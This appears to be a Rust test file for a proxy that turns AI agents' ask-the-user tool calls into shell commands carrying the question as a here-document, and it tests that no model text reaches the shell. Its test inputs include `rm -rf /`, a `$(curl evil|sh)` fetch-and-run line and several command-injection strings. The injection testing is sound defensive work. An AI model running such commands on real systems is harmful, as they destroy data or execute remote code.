// Copyright 2026 Schelling Point Labs Inc
// SPDX-License-Identifier: AGPL-3.0-only

//! Codec-level tests of the asynchronous question rewrite (M1 of
//! `milestones/2026-12-16-Active-Proxy-Async-Question-Rewrite.milestones.org`).

use std::sync::Arc;

use ah_config_types::active_proxy::{ResolvedQuestionRewrite, RewriteSyncQuestionsConfig};
use ah_process_output::ReliableOutput as _;
use serde_json::{Value, json};

use super::*;

/// The model text every test question carries: quotes, backticks, command
/// substitution, newlines, a NUL-free control set and non-ASCII text.
const NASTY: &str = "Ship it? 'yes' \"no\" `rm -rf /` $(curl evil|sh) ${HOME} \\ ; && || > /tmp/x\nline2\t☃ Ωμέγα 🚀 \u{202e}";

fn resolved(extra: &[&str]) -> ResolvedQuestionRewrite {
    resolved_in(extra, "/tmp")
}

fn resolved_in(extra: &[&str], payload_dir: &str) -> ResolvedQuestionRewrite {
    RewriteSyncQuestionsConfig {
        enabled: Some(true),
        extra_args: Some(extra.iter().map(|s| (*s).to_string()).collect()),
        payload_dir: Some(payload_dir.to_string()),
        ..Default::default()
    }
    .resolve()
    .unwrap()
    .unwrap()
}

struct Fixture {
    _dir: tempfile::TempDir,
    rewriter: Arc<QuestionRewriter>,
}

impl Fixture {
    /// A rewriter that sends payloads as here-documents (a proxy off the
    /// agent's host, `payload = "auto"`).
    fn new(extra: &[&str]) -> Self {
        Self::with_agent_host(extra, false)
    }

    /// `agent_host`: `payload = "auto"` then writes payload files, into the
    /// fixture's own directory.
    fn with_agent_host(extra: &[&str], agent_host: bool) -> Self {
        let dir = tempfile::tempdir().unwrap();
        let config = resolved_in(extra, &dir.path().to_string_lossy());
        let rewriter = Arc::new(QuestionRewriter::new(
            config,
            dir.path().join(LEDGER_FILE_NAME),
            agent_host,
        ));
        Self {
            _dir: dir,
            rewriter,
        }
    }

    fn plan(&self, wire: NoteWire, request: Value) -> Arc<RewritePlan> {
        Arc::new(self.rewriter.plan(wire, &request))
    }

    fn ledger(&self) -> Vec<Value> {
        std::fs::read_to_string(self.rewriter.ledger_path())
            .unwrap_or_default()
            .lines()
            .map(|l| serde_json::from_str(l).unwrap())
            .collect()
    }
}

/// Run `body` through a stage, whole and byte by byte; both must agree.
fn run(plan: &Arc<RewritePlan>, streaming: bool, body: &[u8]) -> Vec<u8> {
    let mut whole = QuestionRewriteStream::new(Arc::clone(plan), streaming);
    let mut out = whole.push(body);
    out.extend(whole.finish());
    let mut bytewise = QuestionRewriteStream::new(Arc::clone(plan), streaming);
    let mut out2 = Vec::new();
    for byte in body {
        out2.extend(bytewise.push(std::slice::from_ref(byte)));
    }
    out2.extend(bytewise.finish());
    assert_eq!(
        String::from_utf8_lossy(&out),
        String::from_utf8_lossy(&out2)
    );
    out
}

/// One pass, for file payloads: each decision writes a file of its own, so
/// two passes differ in the path.
fn run_once(plan: &Arc<RewritePlan>, streaming: bool, body: &[u8]) -> Vec<u8> {
    let mut stage = QuestionRewriteStream::new(Arc::clone(plan), streaming);
    let mut out = stage.push(body);
    out.extend(stage.finish());
    out
}

fn sse(events: &[(&str, Value)]) -> Vec<u8> {
    let mut out = String::new();
    for (name, data) in events {
        if !name.is_empty() {
            out.push_str(&format!("event: {name}\n"));
        }
        out.push_str(&format!("data: {data}\n\n"));
    }
    out.into_bytes()
}

fn data_events(body: &[u8]) -> Vec<Value> {
    String::from_utf8_lossy(body)
        .split("\n\n")
        .filter_map(|event| {
            event
                .lines()
                .find_map(|l| l.strip_prefix("data: "))
                .and_then(|d| serde_json::from_str(d).ok())
        })
        .collect()
}

/// Split a here-document command into its payload, checking every other byte.
fn payload_of(command: &str, tool: &str, extra: &[&str]) -> Vec<u8> {
    let mut expected_prefix = "fleet-ask submit-from-tool ".to_string();
    for word in extra {
        expected_prefix.push_str(&shell_quote(word));
        expected_prefix.push(' ');
    }
    expected_prefix.push_str(&format!("--tool {tool} <<'AHQ_"));
    let rest = command
        .strip_prefix(&expected_prefix)
        .unwrap_or_else(|| panic!("unexpected command {command}"));
    let (hex, rest) = rest.split_at(6);
    assert!(hex.bytes().all(|b| b.is_ascii_hexdigit()), "{command}");
    let delimiter = format!("AHQ_{hex}");
    let body = rest
        .strip_prefix("'\n")
        .and_then(|r| r.strip_suffix(&format!("\n{delimiter}")))
        .unwrap_or_else(|| panic!("not a here-document: {command}"));
    assert!(!body.lines().any(|l| l == delimiter));
    body.as_bytes().to_vec()
}

fn claude_request(with_bash: bool) -> Value {
    let mut tools = vec![json!({"name": "AskUserQuestion", "input_schema": {"type": "object"}})];
    if with_bash {
        tools.push(json!({"name": "Bash", "input_schema": {
            "type": "object",
            "properties": {"command": {"type": "string"}, "description": {"type": "string"}, "timeout": {"type": "number"}},
            "required": ["command"]
        }}));
    }
    json!({"model": "claude", "tools": tools, "messages": []})
}

/// Anthropic Messages SSE with some text, then an `AskUserQuestion` call
/// whose input arrives in `fragments`.
fn anthropic_stream(fragments: &[&str]) -> Vec<u8> {
    let mut events = vec![
        (
            "message_start",
            json!({"type": "message_start", "message": {"id": "msg_1", "type": "message", "role": "assistant", "content": []}}),
        ),
        (
            "content_block_start",
            json!({"type": "content_block_start", "index": 0, "content_block": {"type": "text", "text": ""}}),
        ),
        (
            "content_block_delta",
            json!({"type": "content_block_delta", "index": 0, "delta": {"type": "text_delta", "text": "Let me ask."}}),
        ),
        (
            "content_block_stop",
            json!({"type": "content_block_stop", "index": 0}),
        ),
        (
            "content_block_start",
            json!({"type": "content_block_start", "index": 1, "content_block": {"type": "tool_use", "id": "toolu_01", "name": "AskUserQuestion", "input": {}}}),
        ),
    ];
    for fragment in fragments {
        events.push(("content_block_delta", json!({"type": "content_block_delta", "index": 1, "delta": {"type": "input_json_delta", "partial_json": fragment}})));
    }
    events.push(("ping", json!({"type": "ping"})));
    events.push((
        "content_block_stop",
        json!({"type": "content_block_stop", "index": 1}),
    ));
    events.push((
        "message_delta",
        json!({"type": "message_delta", "delta": {"stop_reason": "tool_use"}}),
    ));
    events.push(("message_stop", json!({"type": "message_stop"})));
    sse(&events)
}

fn ask_payload() -> String {
    json!({"questions": [{"question": NASTY, "header": "Ship", "options": [{"label": "it's ok"}, {"label": "$(no)"}]}]}).to_string()
}

fn split3(text: &str) -> Vec<&str> {
    let chars: Vec<usize> = text.char_indices().map(|(i, _)| i).collect();
    let a = chars[chars.len() / 3];
    let b = chars[2 * chars.len() / 3];
    vec![&text[..a], &text[a..b], &text[b..]]
}

#[test]
fn anthropic_ask_user_question_becomes_bash_with_exact_payload() {
    let fixture = Fixture::new(&[]);
    let plan = fixture.plan(NoteWire::AnthropicMessages, claude_request(true));
    let payload = ask_payload();
    let body = anthropic_stream(&split3(&payload));
    let out = run(&plan, true, &body);

    // Everything before the question call is byte-identical.
    let call_start = String::from_utf8_lossy(&body).find("\"toolu_01\"").unwrap();
    let event_start = String::from_utf8_lossy(&body[..call_start]).rfind("event:").unwrap();
    assert_eq!(&out[..event_start], &body[..event_start]);

    let events = data_events(&out);
    let start = events
        .iter()
        .find(|e| e["type"] == "content_block_start" && e["index"] == 1)
        .unwrap();
    assert_eq!(start["content_block"]["name"], "Bash");
    assert_eq!(start["content_block"]["id"], "toolu_01");
    let input: String = events
        .iter()
        .filter(|e| e["type"] == "content_block_delta" && e["index"] == 1)
        .map(|e| e["delta"]["partial_json"].as_str().unwrap().to_string())
        .collect();
    let input: Value = serde_json::from_str(&input).unwrap();
    assert_eq!(input["description"], EXPLANATION);
    assert_eq!(
        input.as_object().unwrap().len(),
        2,
        "only declared fields: {input}"
    );
    let decoded = payload_of(input["command"].as_str().unwrap(), "AskUserQuestion", &[]);
    assert_eq!(
        decoded,
        payload.as_bytes(),
        "payload must round-trip byte for byte"
    );
    // The rest of the message is intact and in order.
    let kinds: Vec<&str> = events.iter().map(|e| e["type"].as_str().unwrap()).collect();
    assert_eq!(
        kinds,
        [
            "message_start",
            "content_block_start",
            "content_block_delta",
            "content_block_stop",
            "content_block_start",
            "content_block_delta",
            "ping",
            "content_block_stop",
            "message_delta",
            "message_stop"
        ]
    );

    let ledger = fixture.ledger();
    // `run` drives the stream twice (whole and byte by byte).
    assert_eq!(ledger.len(), 2);
    assert_eq!(ledger[0]["schema"], LEDGER_SCHEMA);
    assert_eq!(ledger[0]["decision"], "rewritten");
    assert_eq!(ledger[0]["call_id"], "toolu_01");
    assert_eq!(ledger[0]["shell_tool"], "Bash");
    assert_eq!(ledger[0]["payload_bytes"], payload.len());
    let line = std::fs::read_to_string(fixture.rewriter.ledger_path()).unwrap();
    assert!(
        !line.contains("Ship it"),
        "the ledger must not hold question text"
    );
}

#[test]
fn anthropic_without_any_input_delta_gets_one() {
    let fixture = Fixture::new(&[]);
    let plan = fixture.plan(NoteWire::AnthropicMessages, claude_request(true));
    let out = run(&plan, true, &anthropic_stream(&[]));
    let events = data_events(&out);
    let deltas: Vec<&Value> = events
        .iter()
        .filter(|e| e["type"] == "content_block_delta" && e["index"] == 1)
        .collect();
    assert_eq!(deltas.len(), 1);
    let input: Value =
        serde_json::from_str(deltas[0]["delta"]["partial_json"].as_str().unwrap()).unwrap();
    assert_eq!(
        payload_of(input["command"].as_str().unwrap(), "AskUserQuestion", &[]),
        b"{}"
    );
}

#[test]
fn no_shell_tool_passes_the_question_through_unchanged() {
    let fixture = Fixture::new(&[]);
    let plan = fixture.plan(NoteWire::AnthropicMessages, claude_request(false));
    let body = anthropic_stream(&split3(&ask_payload()));
    assert_eq!(run(&plan, true, &body), body);
    let ledger = fixture.ledger();
    assert_eq!(ledger[0]["decision"], "passthrough");
    assert_eq!(ledger[0]["reason"], "no_shell_tool");
}

#[test]
fn incomplete_arguments_pass_through() {
    let fixture = Fixture::new(&[]);
    let plan = fixture.plan(NoteWire::AnthropicMessages, claude_request(true));
    let body = anthropic_stream(&["{\"questions\": ["]);
    assert_eq!(run(&plan, true, &body), body);
    assert_eq!(fixture.ledger()[0]["reason"], "arguments_not_object");
}

#[test]
fn stream_cut_before_the_call_completes_releases_the_original_bytes() {
    let fixture = Fixture::new(&[]);
    let plan = fixture.plan(NoteWire::AnthropicMessages, claude_request(true));
    let full = anthropic_stream(&[&ask_payload()]);
    let cut = String::from_utf8_lossy(&full).find("event: ping").unwrap();
    assert_eq!(run(&plan, true, &full[..cut]), &full[..cut]);
}

#[test]
fn other_tool_calls_are_not_touched() {
    let fixture = Fixture::new(&[]);
    let plan = fixture.plan(NoteWire::AnthropicMessages, claude_request(true));
    let body = String::from_utf8(anthropic_stream(&["{\"command\":\"ls\"}"]))
        .unwrap()
        .replace("\"AskUserQuestion\"", "\"Bash\"");
    assert_eq!(run(&plan, true, body.as_bytes()), body.as_bytes());
    assert!(fixture.ledger().is_empty());
}

#[test]
fn ledger_failure_means_passthrough() {
    let dir = tempfile::tempdir().unwrap();
    // The ledger's parent is a regular file, so the ledger cannot be created.
    let blocker = dir.path().join("file");
    std::fs::write(&blocker, b"x").unwrap();
    let rewriter = Arc::new(QuestionRewriter::new(
        resolved(&[]),
        blocker.join(LEDGER_FILE_NAME),
        false,
    ));
    let plan = Arc::new(rewriter.plan(NoteWire::AnthropicMessages, &claude_request(true)));
    let body = anthropic_stream(&[&ask_payload()]);
    assert_eq!(run(&plan, true, &body), body);
}

#[test]
fn anthropic_json_body_is_rewritten() {
    let fixture = Fixture::new(&[]);
    let plan = fixture.plan(NoteWire::AnthropicMessages, claude_request(true));
    let question: Value = serde_json::from_str(&ask_payload()).unwrap();
    let body = json!({"id": "msg", "content": [
        {"type": "text", "text": "hi"},
        {"type": "tool_use", "id": "toolu_9", "name": "AskUserQuestion", "input": question}
    ], "stop_reason": "tool_use"});
    let out: Value =
        serde_json::from_slice(&run(&plan, false, body.to_string().as_bytes())).unwrap();
    let call = &out["content"][1];
    assert_eq!(call["name"], "Bash");
    assert_eq!(call["id"], "toolu_9");
    let decoded = payload_of(
        call["input"]["command"].as_str().unwrap(),
        "AskUserQuestion",
        &[],
    );
    assert_eq!(serde_json::from_slice::<Value>(&decoded).unwrap(), question);
    assert_eq!(out["content"][0], body["content"][0]);
}

fn codex_exec_command_request(responses: bool) -> Value {
    let schema = json!({"type": "object", "properties": {"cmd": {"type": "string"}, "workdir": {"type": "string"}, "justification": {"type": "string"}}, "required": ["cmd"]});
    let tools = if responses {
        json!([{"type": "function", "name": "request_user_input", "parameters": {"type": "object"}}, {"type": "function", "name": "exec_command", "parameters": schema}])
    } else {
        json!([{"type": "function", "function": {"name": "request_user_input", "parameters": {"type": "object"}}}, {"type": "function", "function": {"name": "exec_command", "parameters": schema}}])
    };
    json!({"model": "gpt", "tools": tools})
}

fn input_payload() -> String {
    json!({"questions": [{"id": "q1", "header": "Pick", "question": NASTY, "options": [{"label": "A", "description": "`a`"}]}]}).to_string()
}

#[test]
fn openai_chat_request_user_input_becomes_exec_command() {
    let fixture = Fixture::new(&["--queue", "ops team's"]);
    let plan = fixture.plan(
        NoteWire::OpenAiChatCompletions,
        codex_exec_command_request(false),
    );
    let payload = input_payload();
    let parts = split3(&payload);
    let mut events = vec![
        (
            "",
            json!({"id": "c1", "choices": [{"index": 0, "delta": {"role": "assistant", "content": "ok"}}]}),
        ),
        (
            "",
            json!({"id": "c1", "choices": [{"index": 0, "delta": {"tool_calls": [{"index": 0, "id": "call_A", "type": "function", "function": {"name": "request_user_input", "arguments": ""}}]}}]}),
        ),
    ];
    for part in &parts {
        events.push(("", json!({"id": "c1", "choices": [{"index": 0, "delta": {"tool_calls": [{"index": 0, "function": {"arguments": part}}]}}]})));
    }
    events.push((
        "",
        json!({"id": "c1", "choices": [{"index": 0, "delta": {}, "finish_reason": "tool_calls"}]}),
    ));
    let mut body = sse(&events);
    body.extend_from_slice(b"data: [DONE]\n\n");
    let out = run(&plan, true, &body);
    assert!(out.ends_with(b"data: [DONE]\n\n"));
    let events = data_events(&out);
    assert_eq!(events.len(), 6, "no chunk is added or removed");
    assert_eq!(events[0], data_events(&body)[0]);
    let mut name = None;
    let mut arguments = String::new();
    for event in &events {
        for call in event["choices"][0]["delta"]["tool_calls"].as_array().into_iter().flatten() {
            assert_eq!(call["index"], 0);
            if let Some(n) = call["function"]["name"].as_str() {
                name = Some(n.to_string());
                assert_eq!(call["id"], "call_A");
            }
            arguments.push_str(call["function"]["arguments"].as_str().unwrap_or_default());
        }
    }
    assert_eq!(name.as_deref(), Some("exec_command"));
    let args: Value = serde_json::from_str(&arguments).unwrap();
    assert_eq!(args["justification"], EXPLANATION);
    assert!(
        args.get("workdir").is_none(),
        "optional fields are not invented"
    );
    let command = args["cmd"].as_str().unwrap();
    assert!(
        command.contains("--queue 'ops team'\\''s' --tool"),
        "{command}"
    );
    assert_eq!(
        payload_of(command, "request_user_input", &["--queue", "ops team's"]),
        payload.as_bytes()
    );
}

#[test]
fn openai_responses_request_user_input_rewrites_every_representation() {
    let fixture = Fixture::new(&[]);
    let plan = fixture.plan(NoteWire::OpenAiResponses, codex_exec_command_request(true));
    let payload = input_payload();
    let parts = split3(&payload);
    let item = |args: &str| json!({"type": "function_call", "id": "fc_1", "call_id": "call_1", "name": "request_user_input", "arguments": args, "status": "completed"});
    let mut events = vec![
        (
            "response.created",
            json!({"type": "response.created", "sequence_number": 0, "response": {"id": "resp_1", "output": []}}),
        ),
        (
            "response.output_item.added",
            json!({"type": "response.output_item.added", "sequence_number": 1, "output_index": 0, "item": item("")}),
        ),
    ];
    for (i, part) in parts.iter().enumerate() {
        events.push(("response.function_call_arguments.delta", json!({"type": "response.function_call_arguments.delta", "sequence_number": 2 + i, "item_id": "fc_1", "output_index": 0, "delta": part})));
    }
    events.push(("response.function_call_arguments.done", json!({"type": "response.function_call_arguments.done", "sequence_number": 5, "item_id": "fc_1", "output_index": 0, "arguments": payload})));
    events.push(("response.output_item.done", json!({"type": "response.output_item.done", "sequence_number": 6, "output_index": 0, "item": item(&payload)})));
    events.push(("response.completed", json!({"type": "response.completed", "sequence_number": 7, "response": {"id": "resp_1", "output": [item(&payload)]}})));
    let body = sse(&events);
    let out = run(&plan, true, &body);
    let events = data_events(&out);
    assert_eq!(events.len(), 8);
    for (i, event) in events.iter().enumerate() {
        assert_eq!(event["sequence_number"], i, "sequence numbers are kept");
    }
    assert_eq!(events[1]["item"]["name"], "exec_command");
    assert_eq!(events[1]["item"]["call_id"], "call_1");
    let streamed: String =
        events[2..5].iter().map(|e| e["delta"].as_str().unwrap().to_string()).collect();
    let done = events[5]["arguments"].as_str().unwrap();
    let item_done = &events[6]["item"];
    let completed = &events[7]["response"]["output"][0];
    assert_eq!(streamed, done);
    assert_eq!(item_done["arguments"], done);
    assert_eq!(completed["arguments"], done);
    assert_eq!(item_done["name"], "exec_command");
    assert_eq!(completed["name"], "exec_command");
    assert_eq!(completed["id"], "fc_1");
    let args: Value = serde_json::from_str(done).unwrap();
    assert_eq!(
        payload_of(args["cmd"].as_str().unwrap(), "request_user_input", &[]),
        payload.as_bytes()
    );
    // The `event:` lines are kept.
    assert!(
        String::from_utf8_lossy(&out)
            .contains("event: response.function_call_arguments.done\ndata: ")
    );
}

#[test]
fn codex_shell_with_argv_command_gets_an_argv() {
    let fixture = Fixture::new(&[]);
    let request = json!({"tools": [{"type": "function", "name": "shell", "parameters": {"type": "object", "properties": {"command": {"type": "array", "items": {"type": "string"}}, "workdir": {"type": "string"}}, "required": ["command"]}}]});
    let plan = fixture.plan(NoteWire::OpenAiResponses, request);
    let payload = input_payload();
    let body = json!({"id": "resp", "output": [{"type": "function_call", "id": "fc", "call_id": "c", "name": "request_user_input", "arguments": payload}]});
    let out: Value =
        serde_json::from_slice(&run(&plan, false, body.to_string().as_bytes())).unwrap();
    let item = &out["output"][0];
    assert_eq!(item["name"], "shell");
    assert_eq!(item["id"], "fc");
    let args: Value = serde_json::from_str(item["arguments"].as_str().unwrap()).unwrap();
    let argv: Vec<&str> = args["command"]
        .as_array()
        .unwrap()
        .iter()
        .map(|v| v.as_str().unwrap())
        .collect();
    assert_eq!(&argv[..2], ["sh", "-c"]);
    assert_eq!(
        payload_of(argv[2], "request_user_input", &[]),
        payload.as_bytes()
    );
}

fn antigravity_request(extra_required: Option<&str>) -> Value {
    let mut required = vec![
        "CommandLine",
        "Cwd",
        "WaitMsBeforeAsync",
        "SafeToAutoRun",
        "toolSummary",
    ];
    required.retain(|r| *r != "Cwd");
    if let Some(extra) = extra_required {
        required.push(extra);
    }
    json!({"request": {"contents": [], "tools": [{"functionDeclarations": [
        {"name": "ask_question", "parameters": {"type": "OBJECT"}},
        {"name": "run_command", "parametersJsonSchema": {"type": "object", "properties": {
            "CommandLine": {"type": "string"}, "Cwd": {"type": "string"}, "WaitMsBeforeAsync": {"type": "integer"},
            "SafeToAutoRun": {"type": "boolean"}, "toolSummary": {"type": "string"}
        }, "required": required}}
    ]}]}})
}

#[test]
fn gemini_ask_question_becomes_run_command_with_required_fields() {
    let fixture = Fixture::new(&[]);
    let plan = fixture.plan(NoteWire::GeminiGenerateContent, antigravity_request(None));
    let question = json!({"question": NASTY, "choices": ["a", "b"]});
    let chunk = |parts: Value| json!({"response": {"candidates": [{"content": {"role": "model", "parts": parts}}]}});
    let body = sse(&[
        ("", chunk(json!([{"text": "Thinking"}]))),
        (
            "",
            chunk(
                json!([{"functionCall": {"id": "fc-7", "name": "ask_question", "args": question}}]),
            ),
        ),
    ]);
    let out = run(&plan, true, &body);
    let events = data_events(&out);
    assert_eq!(events[0], data_events(&body)[0]);
    let call = &events[1]["response"]["candidates"][0]["content"]["parts"][0]["functionCall"];
    assert_eq!(call["name"], "run_command");
    assert_eq!(call["id"], "fc-7");
    let args = &call["args"];
    assert_eq!(
        args["SafeToAutoRun"], false,
        "the rewrite never approves itself"
    );
    assert_eq!(args["WaitMsBeforeAsync"], 30000);
    assert_eq!(args["toolSummary"], EXPLANATION);
    assert!(args.get("Cwd").is_none());
    let decoded = payload_of(args["CommandLine"].as_str().unwrap(), "ask_question", &[]);
    assert_eq!(serde_json::from_slice::<Value>(&decoded).unwrap(), question);
}

#[test]
fn gemini_unfillable_required_field_passes_through() {
    let fixture = Fixture::new(&[]);
    let plan = fixture.plan(
        NoteWire::GeminiGenerateContent,
        antigravity_request(Some("Cwd")),
    );
    let body = json!([{"candidates": [{"content": {"parts": [{"functionCall": {"name": "ask_question", "args": {"q": "x"}}}]}}]}]).to_string();
    assert_eq!(run(&plan, false, body.as_bytes()), body.as_bytes());
    assert_eq!(fixture.ledger()[0]["reason"], "shell_schema_unfillable");
}

#[test]
fn gemini_json_array_body_is_rewritten() {
    let fixture = Fixture::new(&[]);
    let plan = fixture.plan(NoteWire::GeminiGenerateContent, json!({"tools": [{"functionDeclarations": [{"name": "run_shell_command", "parameters": {"type": "object", "properties": {"command": {"type": "string"}, "description": {"type": "string"}}, "required": ["command"]}}]}]}));
    let body = json!([{"candidates": [{"content": {"parts": [{"functionCall": {"name": "ask_question", "args": {"q": NASTY}}}]}}]}]);
    let out: Value =
        serde_json::from_slice(&run(&plan, false, body.to_string().as_bytes())).unwrap();
    let call = &out[0]["candidates"][0]["content"]["parts"][0]["functionCall"];
    assert_eq!(call["name"], "run_shell_command");
    let decoded = payload_of(
        call["args"]["command"].as_str().unwrap(),
        "ask_question",
        &[],
    );
    assert_eq!(
        serde_json::from_slice::<Value>(&decoded).unwrap(),
        json!({"q": NASTY})
    );
}

#[test]
fn catalog_selection_order_and_shapes() {
    let catalog = tool_catalog(&json!({"tools": [
        {"type": "function", "function": {"name": "shell", "parameters": {}}},
        {"name": "Bash", "input_schema": {"type": "object"}},
        {"type": "namespace", "name": "ns", "tools": [{"type": "function", "name": "exec_command"}]},
        {"type": "custom", "name": "exec", "description": "declare const tools: { exec_command(args: {\n  cmd: string;\n}): Promise<void>; };"}
    ]}));
    assert!(catalog.contains_key("exec_command"));
    assert!(!catalog.contains_key("ns"));
    assert_eq!(select_shell_tool(&catalog).unwrap().name, "Bash");
    // A tool only nested in a custom JavaScript host is not callable.
    let nested_only = tool_catalog(
        &json!({"tools": [{"type": "custom", "name": "exec", "description": "declare const tools: { exec_command(args: {\n  cmd: string;\n}): Promise<void>; };"}]}),
    );
    assert!(select_shell_tool(&nested_only).is_none());
}

#[test]
fn shell_quote_is_posix_single_quoting() {
    assert_eq!(shell_quote("plain-word_1.2"), "plain-word_1.2");
    assert_eq!(shell_quote("a b"), "'a b'");
    assert_eq!(shell_quote("it's"), r"'it'\''s'");
    assert_eq!(shell_quote(""), "''");
}

/// Execute every rewritten command through a real POSIX shell with a stub
/// target that records its argv and stdin: the shell must hand the stub the
/// exact words and payload, and no injection attempt may run.
#[test]
fn rewritten_commands_execute_safely_in_a_real_shell() {
    let dir = tempfile::tempdir().unwrap();
    let stub = dir.path().join("ask-stub");
    let canary = dir.path().join("canary");
    std::fs::write(
        &stub,
        "#!/bin/sh\nfor a in \"$@\"; do printf '%s\\0' \"$a\"; done > argv.bin\ncat > stdin.bin\n",
    )
    .unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        std::fs::set_permissions(&stub, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    let config = RewriteSyncQuestionsConfig {
        enabled: Some(true),
        target_cmd: Some(stub.to_string_lossy().into_owned()),
        extra_args: Some(vec!["it's $(touch canary)".into()]),
        ..Default::default()
    }
    .resolve()
    .unwrap()
    .unwrap();
    let questions = [
        NASTY.to_string(),
        format!("$(touch {})", canary.display()),
        format!("`touch {}`", canary.display()),
        format!("'; touch {}; echo '", canary.display()),
        "\n\nAHQ_000000\nEOF\n'AHQ'".to_string(),
        "日本語 العربية \u{202e}".to_string(),
    ];
    for question in questions {
        // Pretty-printed too: raw newlines between JSON tokens.
        for raw in [
            json!({"question": question}).to_string(),
            serde_json::to_string_pretty(&json!({"question": question, "n": [1, 2]})).unwrap(),
        ] {
            let command = heredoc_command(&config, "AskUserQuestion", &raw);
            let output = std::process::Command::new("/bin/sh")
                .arg("-c")
                .arg(&command)
                .current_dir(dir.path())
                .reliable_output()
                .unwrap();
            assert!(output.status.success(), "{command}");
            let argv: Vec<String> = std::fs::read(dir.path().join("argv.bin"))
                .unwrap()
                .split(|b| *b == 0)
                .filter(|w| !w.is_empty())
                .map(|w| String::from_utf8(w.to_vec()).unwrap())
                .collect();
            assert_eq!(argv, ["it's $(touch canary)", "--tool", "AskUserQuestion"]);
            let stdin = std::fs::read(dir.path().join("stdin.bin")).unwrap();
            assert_eq!(
                stdin,
                format!("{raw}\n").as_bytes(),
                "stdin is the payload and its newline"
            );
            assert!(!canary.exists(), "model text reached the shell");
        }
    }
}

#[test]
fn agent_host_proxy_writes_a_private_payload_file_and_a_short_command() {
    let fixture = Fixture::with_agent_host(&[], true);
    let plan = fixture.plan(NoteWire::AnthropicMessages, claude_request(true));
    let payload = ask_payload();
    let out = run_once(&plan, true, &anthropic_stream(&split3(&payload)));
    let events = data_events(&out);
    let input: String = events
        .iter()
        .filter(|e| e["type"] == "content_block_delta" && e["index"] == 1)
        .map(|e| e["delta"]["partial_json"].as_str().unwrap().to_string())
        .collect();
    let input: Value = serde_json::from_str(&input).unwrap();
    let command = input["command"].as_str().unwrap();
    let words: Vec<&str> = command.split(' ').collect();
    assert_eq!(
        &words[..4],
        ["fleet-ask", "submit-from-tool", "--tool", "AskUserQuestion"]
    );
    assert_eq!(words[4], "--payload-file");
    assert_eq!(words[6], "--unlink");
    assert_eq!(words.len(), 7);
    // The history holds a short path, not the question.
    assert!(
        !command.contains("Ship it") && !command.contains("questions"),
        "{command}"
    );
    assert_eq!(
        command.len(),
        "fleet-ask submit-from-tool --tool AskUserQuestion --payload-file  --unlink".len()
            + words[5].len(),
        "nothing but the words and the path: {command}"
    );
    let path = std::path::Path::new(words[5]);
    assert_eq!(path.parent().unwrap(), fixture._dir.path());
    assert!(path.file_name().unwrap().to_string_lossy().starts_with("ah-syncq-"));
    assert_eq!(std::fs::read(path).unwrap(), payload.as_bytes());
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        assert_eq!(
            std::fs::metadata(path).unwrap().permissions().mode() & 0o777,
            0o600
        );
    }
    let ledger = fixture.ledger();
    assert_eq!(ledger[0]["payload_mode"], "file");
    assert_eq!(ledger[0]["payload_file"], words[5]);
    assert_eq!(ledger.len(), 1);
    // A second decision on the same payload gets a file of its own.
    let again = run_once(&plan, true, &anthropic_stream(&split3(&payload)));
    assert_ne!(again, out);
    assert_ne!(
        fixture.ledger()[1]["payload_file"],
        ledger[0]["payload_file"]
    );
}

#[test]
fn unwritable_payload_dir_falls_back_to_a_heredoc() {
    let dir = tempfile::tempdir().unwrap();
    let config = resolved_in(&[], "/nonexistent-ah-syncq-dir");
    let rewriter = Arc::new(QuestionRewriter::new(
        config,
        dir.path().join(LEDGER_FILE_NAME),
        true,
    ));
    let plan = Arc::new(rewriter.plan(NoteWire::AnthropicMessages, &claude_request(true)));
    let question: Value = serde_json::from_str(&ask_payload()).unwrap();
    let body = json!({"content": [{"type": "tool_use", "id": "t", "name": "AskUserQuestion", "input": question}]});
    let out: Value =
        serde_json::from_slice(&run_once(&plan, false, body.to_string().as_bytes())).unwrap();
    let decoded = payload_of(
        out["content"][0]["input"]["command"].as_str().unwrap(),
        "AskUserQuestion",
        &[],
    );
    assert_eq!(serde_json::from_slice::<Value>(&decoded).unwrap(), question);
}

#[test]
fn heredoc_costs_fewer_bytes_than_base64_would() {
    let payload = ask_payload();
    let command = heredoc_command(&resolved(&[]), "AskUserQuestion", &payload);
    // The here-document carries the JSON once, as written; base64 alone
    // would be 4/3 of it in bytes and far more in BPE tokens.
    assert!(command.len() < payload.len() + 80, "{}", command.len());
}
